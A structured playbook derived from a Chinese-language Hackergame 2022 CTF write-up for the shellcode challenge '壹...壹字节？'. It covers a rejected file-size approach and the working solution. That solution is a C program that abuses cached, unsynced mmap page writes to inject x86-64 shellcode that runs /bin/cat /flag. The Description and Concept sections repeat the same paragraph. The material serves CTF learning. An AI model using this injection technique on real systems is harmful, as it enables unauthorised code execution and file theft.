# 壹...壹字节？

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AAB20F1901D123B4`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: players/cvhc/壹...壹字节？.md
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/cvhc/壹...壹字节？.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Unknown
**Difficulty:** 

## Description

这题我尝试了很久，最后一天才试出来。不过做出后就索然无味了，知识点非常具体，大概也没什么意外解法吧。但总共只有10个人解出，是我做出来的题目中完成人数最少的。还是写一下探索过程吧。

## Concept

这题我尝试了很久，最后一天才试出来。不过做出后就索然无味了，知识点非常具体，大概也没什么意外解法吧。但总共只有10个人解出，是我做出来的题目中完成人数最少的。还是写一下探索过程吧。

## Objective

Reproduce the documented solution for 壹...壹字节？ and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 操纵文件大小？
- 回到 mmap

## Tools

file

## Phases

### analysis: 操纵文件大小？

另一个思考的方向是，能不能创建一个 st_size > 1，但 fstat 读出来 size = 1 的文件。 软链接本身的 size 是指向路径长度决定的，指向1个字节文件名就能得到 st_size = 1 的软链接。但 pwn.c 中 open 时已经 follow 了软链接，fstat 并不会读到软链接本身的大小。 还考虑了有没有可能创建一个超大的 sparse file，使得 st_size 无法表示其大小而溢出。查到 64 位系统上 st_size 是64位有符号整数，但通过 ftruncate 能创建的最大文件大小也就局限在 INT64_MAX 了：

Documented artifact:
$ truncate -s 9223372036854775807 bigfile
$ ls -lh bigfile
-rw-r--r-- 1 cuihao cuihao 8.0E Oct 30 09:16 bigfile
$ truncate -s 9223372036854775808 bigfile
truncate: Invalid number: ‘9223372036854775808’: Value too large for defined data type

### analysis: 回到 mmap

最后解法就同官方题解，自己发现了 mmap 没写回的页面修改仍然会被 cache 并且影响其他进程，以此注入超过1字节的 shellcode：

```text
#include 
#include 
#include 
#include 
#include 

const unsigned char shellcode[] = "H1\xc0PH\xbb/bin/catSH\x89\xe7H\xbb/flag\x00\x00\x00SH\x89\xe3PSWH\x89\xe6H1\xd2\xb0;\x0f\x05";
// xorq   %rax, %rax
// pushq  %rax
// movq   $0x7461632f6e69622f, %rbx
// pushq  %rbx
// movq   %rsp, %rdi  # (%rdi) = /bin/cat
// movq   $0x67616c662f, %rbx
// pushq  %rbx
// movq   %rsp, %rbx  # (%rbx) = /flag
// pushq  %rax
// pushq  %rbx
// pushq  %rdi
// movq   %rsp, %rsi
// xorq   %rdx, %rdx
// movb   $0x3b, %al
// syscall

int main() {
    int fd = open("shellcode", O_RDWR | O_CREAT, (mode_t)0600);
    write(fd, "\x90", 1);
    fsync(fd);

    char *buf = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_SHARED, fd, 0); 
    
    memcpy(buf + 1, shellcode, sizeof(shellcode));

    return 0;
}
```

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `players/cvhc/壹...壹字节？.md`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/cvhc/壹...壹字节？.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
